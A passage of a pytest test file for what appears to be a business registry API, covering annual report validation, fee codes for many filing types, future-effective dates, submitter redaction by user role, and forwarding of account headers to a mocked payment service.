        assert rv.json == {"detail": "Unsupported media type '' in request. 'application/json' is required."}

    if rv.status_code == HTTPStatus.BAD_REQUEST:
        assert rv.json['errors'][0] == {'message': f'No filing json data in body of post for {identifier}.'}


def test_file_ar_no_agm_coop(session, client, jwt):
    """Assert that filing AR as COOP with no AGM date fails."""
    identifier = 'CP7654399'
    b = business = factory_business(identifier,
                                    founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2)),
                                    last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date()
                                    )
    factory_business_mailing_address(business)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > LegislationDatetime.now().date():
        annual_report_date = LegislationDatetime.now().date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['header']['date'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = None
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json['errors'][0]['error'] == ('Annual General Meeting Date must be a '
                                             'valid date when submitting an Annual Report in the current year.')


@integration_payment
def test_file_ar_no_agm_bcorp(session, client, jwt):
    """Assert that filing AR as BCORP with no AGM date succeeds."""
    identifier = 'CP7654399'
    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, 'B')
    factory_business_mailing_address(b)
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['annualReport']['annualReportDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['header']['date'] = datetime.now(UTC).date().isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = None
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED


def test_calc_annual_report_date(session, client, jwt):
    """Assert that nextAnnualReport is the anniversary of the business recognition."""
    identifier = 'CP7654399'
    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, 'B')
    factory_business_mailing_address(b)
    assert b.next_anniversary.date().isoformat() == datetime.now(UTC).date().isoformat()


DISSOLUTION_VOLUNTARY_FILING = copy.deepcopy(FILING_HEADER)
DISSOLUTION_VOLUNTARY_FILING['filing']['dissolution'] = DISSOLUTION
DISSOLUTION_VOLUNTARY_FILING['filing']['dissolution']['dissolutionType'] = 'voluntary'

# FUTURE: use RESTORATION_FILING from business schema data when restoration filing work has been done
RESTORATION_FILING = copy.deepcopy(FILING_HEADER)
RESTORATION_FILING['filing']['restoration'] = RESTORATION

RESTORATION_FULL_FILING = copy.deepcopy(RESTORATION_FILING)
RESTORATION_FULL_FILING['filing']['restoration']['type'] = 'fullRestoration'

RESTORATION_LIMITED_FILING = copy.deepcopy(RESTORATION_FILING)
RESTORATION_LIMITED_FILING['filing']['restoration']['type'] = 'limitedRestoration'

RESTORATION_LIMITED_EXT_FILING = copy.deepcopy(RESTORATION_FILING)
RESTORATION_LIMITED_EXT_FILING['filing']['restoration']['type'] = 'limitedRestorationExtension'

RESTORATION_LIMITED_TO_FULL_FILING = copy.deepcopy(RESTORATION_FILING)
RESTORATION_LIMITED_TO_FULL_FILING['filing']['restoration']['type'] = 'limitedRestorationToFull'

AMALGAMATION_OUT_FILING = copy.deepcopy(FILING_HEADER)
AMALGAMATION_OUT_FILING['filing']['amalgamationOut'] = {}

CONTINUATION_OUT_FILING = copy.deepcopy(FILING_HEADER)
CONTINUATION_OUT_FILING['filing']['continuationOut'] = {}

# FUTURE: use AGM_LOCATION_CHANGE_FILING from business schema data when AGM location change filing work has been done
AGM_LOCATION_CHANGE_FILING = copy.deepcopy(FILING_HEADER)
AGM_LOCATION_CHANGE_FILING['filing']['agmLocationChange'] = {}

# FUTURE: use AGM_EXTENSION_FILING from business schema data when AGM Extension filing work has been done
AGM_EXTENSION_FILING = copy.deepcopy(FILING_HEADER)
AGM_EXTENSION_FILING['filing']['agmExtension'] = {}

SPECIAL_RESOLUTION_NO_CON_FILING = copy.deepcopy(CP_SPECIAL_RESOLUTION_TEMPLATE)
del SPECIAL_RESOLUTION_NO_CON_FILING['filing']['changeOfName']

NOTICE_OF_WITHDRAWAL = copy.deepcopy(FILING_HEADER)
NOTICE_OF_WITHDRAWAL['filing']['noticeOfWithdrawal'] = {}


def _get_expected_fee_code(free, filing_name, filing_json: dict, legal_type):
    """Return fee codes for legal type."""
    filing_sub_type = Filing.get_filings_sub_type(filing_name, filing_json)
    if free:
        if filing_sub_type:
            return Filing.FILINGS[filing_name].get(filing_sub_type, {}).get('free', {}).get('codes', {}).get(legal_type)
        else:
            return Filing.FILINGS[filing_name].get('free', {}).get('codes', {}).get(legal_type)

    if filing_sub_type:
        return Filing.FILINGS[filing_name].get(filing_sub_type, {}).get('codes', {}).get(legal_type)

    return Filing.FILINGS[filing_name].get('codes', {}).get(legal_type)


@pytest.mark.parametrize(
    'identifier, base_filing, filing_name, orig_legal_type, free, additional_fee_codes, has_fed',
    [
        ('BC1234567', ALTERATION_FILING_TEMPLATE, 'alteration', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234568', ALTERATION_FILING_TEMPLATE, 'alteration', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', TRANSITION_FILING_TEMPLATE, 'transition', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234568', TRANSITION_FILING_TEMPLATE, 'transition', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234569', ANNUAL_REPORT, 'annualReport', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234569', FILING_HEADER, 'changeOfAddress', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234569', FILING_HEADER, 'changeOfDirectors', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234569', FILING_HEADER, 'changeOfDirectors', Business.LegalTypes.BCOMP.value, True, [], False),
        ('BC1234569', CORRECTION_INCORPORATION, 'correction', Business.LegalTypes.BCOMP.value, False, [], False),
        ('CP1234567', ANNUAL_REPORT, 'annualReport', Business.LegalTypes.COOP.value, False, [], False),
        ('CP1234567', FILING_HEADER, 'changeOfAddress', Business.LegalTypes.COOP.value, False, [], False),
        ('CP1234567', FILING_HEADER, 'changeOfDirectors', Business.LegalTypes.COOP.value, False, [], False),
        ('CP1234567', CORRECTION_AR, 'correction', Business.LegalTypes.COOP.value, False, [], False),
        ('CP1234567', FILING_HEADER, 'changeOfDirectors', Business.LegalTypes.COOP.value, True, [], False),
        ('T1234567', INCORPORATION_FILING_TEMPLATE, 'incorporationApplication',
         Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.COMP.value, False, [], False),
        ('CP1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.COOP.value, False,
            ['AFDVT', 'SPRLN', 'DIS_VOL'], False),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.BC_ULC_COMPANY.value,
            False, [], False),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.BC_CCC.value,
            False, [], False),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.LIMITED_CO.value,
            False, [], False),
        ('BC1234567', RESTORATION_FULL_FILING, 'restoration', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', RESTORATION_FULL_FILING, 'restoration', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', RESTORATION_FULL_FILING, 'restoration', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', RESTORATION_FULL_FILING, 'restoration', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_FILING, 'restoration', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_FILING, 'restoration', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_FILING, 'restoration', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_FILING, 'restoration', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_EXT_FILING, 'restoration', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_EXT_FILING, 'restoration', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_EXT_FILING, 'restoration', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_EXT_FILING, 'restoration', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_TO_FULL_FILING, 'restoration', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_TO_FULL_FILING, 'restoration', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_TO_FULL_FILING, 'restoration', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', RESTORATION_LIMITED_TO_FULL_FILING, 'restoration', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', AMALGAMATION_OUT_FILING, 'amalgamationOut', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', AMALGAMATION_OUT_FILING, 'amalgamationOut', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', AMALGAMATION_OUT_FILING, 'amalgamationOut', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', AMALGAMATION_OUT_FILING, 'amalgamationOut', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', CONTINUATION_OUT_FILING, 'continuationOut', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', CONTINUATION_OUT_FILING, 'continuationOut', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', CONTINUATION_OUT_FILING, 'continuationOut', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', CONTINUATION_OUT_FILING, 'continuationOut', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', AGM_LOCATION_CHANGE_FILING, 'agmLocationChange', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', AGM_LOCATION_CHANGE_FILING, 'agmLocationChange', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', AGM_LOCATION_CHANGE_FILING, 'agmLocationChange', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', AGM_LOCATION_CHANGE_FILING, 'agmLocationChange', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', AGM_EXTENSION_FILING, 'agmExtension', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', AGM_EXTENSION_FILING, 'agmExtension', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', AGM_EXTENSION_FILING, 'agmExtension', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', AGM_EXTENSION_FILING, 'agmExtension', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('BC1234567', ALTERATION_FILING_TEMPLATE, 'alteration', Business.LegalTypes.COMP.value, False, [], True),
        ('BC1234568', ALTERATION_FILING_TEMPLATE, 'alteration', Business.LegalTypes.BCOMP.value, False, [], True),
        ('T1234567', INCORPORATION_FILING_TEMPLATE, 'incorporationApplication',
         Business.LegalTypes.BCOMP.value, False, [], True),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.BCOMP.value, False, [], True),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.COMP.value, False, [], True),
        ('CP1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.COOP.value, False,
            ['AFDVT', 'SPRLN', 'DIS_VOL'], True),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.BC_ULC_COMPANY.value,
            False, [], True),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.BC_CCC.value,
            False, [], True),
        ('BC1234567', DISSOLUTION_VOLUNTARY_FILING, 'dissolution', Business.LegalTypes.LIMITED_CO.value,
            False, [], True),
        ('CP1234567', SPECIAL_RESOLUTION_NO_CON_FILING, 'specialResolution', Business.LegalTypes.COOP.value,
         False, [], False),
        ('CP1234567', CP_SPECIAL_RESOLUTION_TEMPLATE, 'specialResolution', Business.LegalTypes.COOP.value,
         False, ['SPRLN', 'OTCON'], False),
        ('BC1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.COMP.value, False, [], False),
        ('BC1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.BCOMP.value, False, [], False),
        ('BC1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.BC_ULC_COMPANY.value, False, [], False),
        ('BC1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.BC_CCC.value, False, [], False),
        ('C1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.CONTINUE_IN.value, False, [], False),
        ('C1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.BCOMP_CONTINUE_IN.value, False, [], False),
        ('C1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.ULC_CONTINUE_IN.value, False, [], False),
        ('C1234567', NOTICE_OF_WITHDRAWAL, 'noticeOfWithdrawal', Business.LegalTypes.CCC_CONTINUE_IN.value, False, [], False),
    ]
)
def test_get_correct_fee_codes(
        session, identifier, base_filing, filing_name, orig_legal_type, free, additional_fee_codes, has_fed):
    """Assert fee codes are properly assigned to filings before sending to payment."""
    # setup
    expected_fee_code = _get_expected_fee_code(free, filing_name, base_filing, orig_legal_type)

    business = None
    if not identifier.startswith('T'):
        business = factory_business(identifier=identifier, entity_type=orig_legal_type)
    # set filing
    filing = copy.deepcopy(base_filing)
    filing['filing']['business']['identifier'] = identifier
    filing['filing']['business']['legalType'] = orig_legal_type
    filing['filing']['header']['name'] = filing_name

    if has_fed:
        filing['filing']['header']['effectiveDate'] = "2999-01-01T00:00:00+00:00"

    if filing_name == 'alteration':
        filing['filing'][filing_name]['business']['legalType'] = orig_legal_type
    elif filing_name == 'transition':
        filing['filing']['business']['legalType'] = orig_legal_type
    elif filing_name == 'changeOfAddress':
        filing['filing'][filing_name] = CHANGE_OF_ADDRESS
    elif filing_name == 'changeOfDirectors':
        filing['filing'][filing_name] = copy.deepcopy(CHANGE_OF_DIRECTORS)
        if free:
            for director in filing['filing']['changeOfDirectors']['directors']:
                if not all(action in ['nameChanged', 'addressChanged'] for action in director.get('actions', [])):
                    director['actions'] = ['nameChanged', 'addressChanged']
        else:
            assert len(filing['filing']['changeOfDirectors']['directors']) > 1
            filing['filing']['changeOfDirectors']['directors'][0]['actions'] = ['ceased', 'nameChanged']
            filing['filing']['changeOfDirectors']['directors'][1]['actions'] = ['nameChanged', 'addressChanged']

    # get fee code and future effective date
    filing_type = ListFilingResource.get_filing_types(business, filing)[0]
    fee_code = filing_type['filingTypeCode']
    future_effective = filing_type.get('futureEffective')

    # verify fee code and future effective date
    if has_fed:
        assert future_effective is True
    else:
        if filing_name in ['incorporationApplication', 'alteration', 'dissolution']:
            assert future_effective is False
        else:
            assert future_effective is None

    fee_codes = ListFilingResource.get_filing_types(business, filing)
    assert fee_codes
    if len(fee_codes) == 1:
        fee_code = fee_codes[0]['filingTypeCode']
        assert fee_code == expected_fee_code
    else:
        assert len(additional_fee_codes) == len(fee_codes)
    assert all(elem in map(lambda x: x['filingTypeCode'], fee_codes) for elem in additional_fee_codes)


@integration_payment
def test_coa_future_effective(session, client, jwt):
    """Assert future effective changes do not affect Coops, and that BCORP change of address if future-effective."""
    coa = copy.deepcopy(FILING_HEADER)
    coa['filing']['header']['name'] = 'changeOfAddress'
    coa['filing']['changeOfAddress'] = CHANGE_OF_ADDRESS
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['deliveryAddress']['addressCountry'] = 'CA'
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['mailingAddress']['addressCountry'] = 'CA'
    identifier = 'CP1234567'
    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None)
    factory_business_mailing_address(b)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=coa,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )
    assert rv.status_code == HTTPStatus.CREATED
    # assert 'effectiveDate' not in rv.json['filing']['header']

    identifier = 'CP7654321'
    bc = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, Business.LegalTypes.BCOMP.value)
    factory_business_mailing_address(bc)
    coa['filing']['business']['identifier'] = identifier

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=coa,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED
    assert 'effectiveDate' in rv.json['filing']['header']
    effective_date = parse(rv.json['filing']['header']['effectiveDate'])
    valid_date = LegislationDatetime.tomorrow_one_minute_after_midnight()
    assert effective_date == valid_date


@pytest.mark.parametrize(
    'test_name, submitter_role, jwt_role, username, firstname, lastname, login_source, expected',
    [
        ('staff-staff', UserRoles.staff, UserRoles.staff, 'idir/staff-user', None, None, 'IDIR', 'staff-user'),
        ('system-staff', UserRoles.system, UserRoles.staff, 'system', None, None, None, 'system'),
        ('unknown-staff', None, UserRoles.staff, 'some-user', None, None, None, 'some-user'),
        ('system-public', UserRoles.system, UserRoles.public_user, 'system', None, None, None, 'Registry Staff'),
        ('staff-public', UserRoles.staff, UserRoles.public_user, 'idir/staff-user', None, None, 'BCSC', 'Registry Staff'),
        ('public-staff', UserRoles.public_user, UserRoles.staff, 'bcsc/public_user', None, None, None, 'bcsc/public_user'),
        ('public-public', UserRoles.public_user, UserRoles.public_user, 'bcsc/public_user', None, None, None, 'bcsc/public_user'),
        ('unknown-public', None, UserRoles.public_user, 'some-user', None, None, None, 'some-user'),
        ('missing-role-bcsc', None, UserRoles.public_user, 'bcsc/public_user', 'Susan', 'Smith', 'BCSC', 'S. Smith'),
        ('missing-role-idir-public', None, UserRoles.public_user, 'idir/staff-user', 'Susan', 'Smith', 'IDIR',
         'Registry Staff'),
        ('missing-role-idir-staff', None, UserRoles.staff, 'idir/staff-user', 'Susan', 'Smith', 'IDIR',
         'Susan Smith'),
    ]
)
def test_filing_redaction(app, session, client, requests_mock, jwt, test_name, submitter_role, jwt_role, username,
                          firstname, lastname, login_source, expected):
    """Assert that the core filing is saved to the backing store."""
    from legal_api.core.filing import Filing as CoreFiling
    try:
        identifier = 'BC1234567'
        filing = CoreFiling()
        filing_submission = {
            'filing': {
                'header': {
                    'name': 'specialResolution',
                    'date': '2019-04-08'
                },
                'specialResolution': {
                    'resolution': 'Year challenge is hitting oppo for the win.'
                }}}
        user = factory_user(username, firstname, lastname)
        user.login_source = login_source
        user.save()
        business = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, Business.LegalTypes.BCOMP.value)
        filing.json = filing_submission
        filing.save()
        filing._storage.business_id = business.id
        filing._storage.submitter_id = user.id
        filing._storage.submitter_roles = submitter_role
        filing.save()
        filing_id = filing.id

        if jwt_role == UserRoles.public_user:        
            # mock response from auth to give view access
            requests_mock.get(f"{app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations", json={'roles': ['view']})

        rv = client.get(f'/api/v2/businesses/{identifier}/filings/{filing_id}',
                        headers=create_header(jwt, [jwt_role], identifier))

    except Exception as err:
        print(err)

    assert rv.status_code == HTTPStatus.OK
    assert rv.json['filing']['header']['submitter'] == expected


@pytest.mark.parametrize(
    'test_name, legal_type, identifier, future_effective_date_expected',
    [
        ('BEN', Business.LegalTypes.BCOMP.value, 'BC1111111', True),
        ('ULC', Business.LegalTypes.BC_ULC_COMPANY.value, 'BC1111112', True),
        ('CC', Business.LegalTypes.BC_CCC.value, 'BC1111113', True),
        ('BC', Business.LegalTypes.COMP.value, 'BC1111114', True),
        ('CP', Business.LegalTypes.COOP.value, 'CP1234567', False),
    ]
)
def test_coa(session, requests_mock, client, jwt, test_name, legal_type, identifier, future_effective_date_expected):
    """Assert COA is applied correctly for entity types."""
    coa = copy.deepcopy(FILING_HEADER)
    coa['filing']['header']['name'] = 'changeOfAddress'
    coa['filing']['changeOfAddress'] = CHANGE_OF_ADDRESS
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['deliveryAddress']['addressCountry'] = 'CA'
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['mailingAddress']['addressCountry'] = 'CA'

    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, legal_type)
    factory_business_mailing_address(b)
    coa['filing']['business']['identifier'] = identifier

    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322,
                             'statusCode': 'COMPLETED',
                             'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=coa,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED

    assert 'effectiveDate' in rv.json['filing']['header']

    if future_effective_date_expected:
        effective_date = parse(rv.json['filing']['header']['effectiveDate'])
        valid_date = LegislationDatetime.tomorrow_one_minute_after_midnight()
        assert effective_date == valid_date

        assert 'futureEffectiveDate' in rv.json['filing']['header']
        future_effective_date = parse(rv.json['filing']['header']['futureEffectiveDate'])
        assert future_effective_date == valid_date
    else:
        assert 'futureEffectiveDate' not in rv.json['filing']['header']


def test_create_invoice_forwards_account_linking_key(session, requests_mock, client, jwt):
    """Assert that create_invoice forwards the Account-Linking-Key header when present on the request."""
    identifier = 'CP1234567'
    coa = copy.deepcopy(FILING_HEADER)
    coa['filing']['header']['name'] = 'changeOfAddress'
    coa['filing']['changeOfAddress'] = CHANGE_OF_ADDRESS
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['deliveryAddress']['addressCountry'] = 'CA'
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['mailingAddress']['addressCountry'] = 'CA'
    coa['filing']['business']['identifier'] = identifier

    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, Business.LegalTypes.COOP.value)
    factory_business_mailing_address(b)

    pay_mock = requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                                  json={'id': 21322,
                                        'statusCode': 'COMPLETED',
                                        'isPaymentActionRequired': False},
                                  status_code=HTTPStatus.CREATED)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=coa,
                     headers=create_header(jwt, [STAFF_ROLE], identifier,
                                           **{'Account-Linking-Key': 'test-linking-key'})
                     )

    assert rv.status_code == HTTPStatus.CREATED
    assert pay_mock.last_request.headers.get('Account-Linking-Key') == 'test-linking-key'


@pytest.mark.parametrize('test_name, role, feature_on, account_id, linking_key, expected_account', [
    ('public_user', PUBLIC_USER, True, '12345', None, '12345'),
    ('public_user_feature_off', PUBLIC_USER, False, '12345', None, None),
    ('public_user_linking_key', PUBLIC_USER, True, '12345', 'test-linking-key', '12345'),
    ('public_user_linking_key_feature_off', PUBLIC_USER, False, '12345', 'test-linking-key', None),
    ('staff_linking_key', STAFF_ROLE, True, '12345', 'test-linking-key', None),
    ('public_user_placeholder_account', PUBLIC_USER, True, '0', None, None),
    ('staff', STAFF_ROLE, True, '12345', None, None),
    ('system', SYSTEM_ROLE, True, '12345', None, None),
    ('colin', COLIN_SVC_ROLE, True, '12345', None, None),
    ('sbc_staff', SBC_STAFF_ROLE, True, '12345', None, None),
    ('maximus_staff', MAXIMUS_STAFF_ROLE, True, '12345', None, None),
    ('contact_centre_staff', CONTACT_CENTRE_STAFF_ROLE, True, '12345', None, None),
    ('sbc_finance_staff', SBC_FINANCE_STAFF_ROLE, True, '12345', None, None),
])
def test_create_invoice_forwards_account_id(session, requests_mock, client, jwt, monkeypatch,
                                            test_name, role, feature_on, account_id, linking_key, expected_account,
                                            authorized_business_filing_user):
    """Assert that create_invoice forwards a real Account-Id to pay-api only for callers authorized through auth."""
    mock_new_feature(monkeypatch, 'authV2AccountId', feature_on)
    identifier = 'CP1234567'
    coa = copy.deepcopy(FILING_HEADER)
    coa['filing']['header']['name'] = 'changeOfAddress'
    coa['filing']['changeOfAddress'] = copy.deepcopy(CHANGE_OF_ADDRESS)
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['deliveryAddress']['addressCountry'] = 'CA'
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['mailingAddress']['addressCountry'] = 'CA'
    coa['filing']['business']['identifier'] = identifier

    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, Business.LegalTypes.COOP.value)
    factory_business_mailing_address(b)

    requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations",
                      json={'roles': ['edit', 'view']})
    pay_mock = requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                                  json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                                  status_code=HTTPStatus.CREATED)
    extra_headers = {'Account-Id': account_id}
    if linking_key:
        extra_headers['Account-Linking-Key'] = linking_key

    business_filings_module = 'legal_api.resources.v2.business.business_filings.business_filings'
    with patch(f'{business_filings_module}.is_allowed', return_value=True), \
            patch(f'{business_filings_module}.validate', return_value=None):
        rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                         json=coa,
                         headers=create_header(jwt, [role], identifier, **extra_headers))

    assert rv.status_code == HTTPStatus.CREATED
    assert pay_mock.last_request.headers.get('Account-Id') == expected_account


@pytest.mark.parametrize(
    'test_name, pay_response_account, expected_payment_account',
    [
        ('use_payment_account_from_pay', {'accountId': '9999', 'accountName': 'Vendor Account'}, '9999'),
        ('no_payment_account_fallsback_to_default', None, '12345'),
    ]
)
def test_create_invoice_uses_paying_account(session, requests_mock, client, jwt,
                                            test_name, pay_response_account, expected_payment_account):
    """Assert that the account pay-api charged is stored as the payment account, falling back to the header."""
    identifier = 'CP1234567'
    coa = copy.deepcopy(FILING_HEADER)
    coa['filing']['header']['name'] = 'changeOfAddress'
    coa['filing']['changeOfAddress'] = CHANGE_OF_ADDRESS
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['deliveryAddress']['addressCountry'] = 'CA'
    coa['filing']['changeOfAddress']['offices']['registeredOffice']['mailingAddress']['addressCountry'] = 'CA'
    coa['filing']['business']['identifier'] = identifier

    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR), None, Business.LegalTypes.COOP.value)
    factory_business_mailing_address(b)

    pay_response = {'id': 22222, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False}
    if pay_response_account:
        pay_response['paymentAccount'] = pay_response_account
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'), json=pay_response, status_code=HTTPStatus.CREATED)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=coa,
                     headers=create_header(jwt, [STAFF_ROLE], identifier,
                                           **{'accountID': '12345', 'Account-Linking-Key': 'test-linking-key'})
                     )

    assert rv.status_code == HTTPStatus.CREATED
    filing = Filing.find_by_id(rv.json['filing']['header']['filingId'])
    assert filing.payment_account == expected_payment_account
    assert rv.json['filing']['header']['paymentAccount'] == expected_payment_account


def test_rules_memorandum_in_sr(session, mocker, requests_mock, client, jwt, ):
    """Assert if both rules update in sr, and rules file key is provided"""
    mocker.patch('legal_api.services.filings.validations.alteration.validate_pdf',
                 return_value=[])

    identifier = 'CP1234567'
    b = factory_business(identifier, (datetime.now(UTC) - datedelta.YEAR * 10), None, Business.LegalTypes.COOP.value)
    factory_business_mailing_address(b)
    sr = copy.deepcopy(CP_SPECIAL_RESOLUTION_TEMPLATE)
    del sr['filing']['changeOfName']
    sr['filing']['alteration'] = {}
    sr['filing']['alteration']['rulesFileKey'] = 'some_key'
    sr['filing']['alteration']['business'] = {
        'legalType': 'CP'
    }
    sr['filing']['alteration']['rulesInResolution'] = True

    sr['filing']['business']['identifier'] = identifier

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=sr,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )
    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json.get('errors')
    error = 'Cannot provide both file upload and rules change in SR'
    assert rv.json.get('errors')[0].get('error') == error

    sr['filing']['alteration']['memorandumFileKey'] = 'some_key'
    sr['filing']['alteration']['memorandumInResolution'] = True
    sr['filing']['alteration']['rulesInResolution'] = False

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=sr,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )
    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json.get('errors')
    error = 'Cannot provide both file upload and memorandum change in SR'
    assert rv.json.get('errors')[0].get('error') == error


@pytest.mark.parametrize(
    'filing_status, review_status',
    [
        (Filing.Status.DRAFT.value, None),
        (Filing.Status.CHANGE_REQUESTED.value, ReviewStatus.CHANGE_REQUESTED),
        (Filing.Status.APPROVED.value, ReviewStatus.APPROVED),
    ]
)
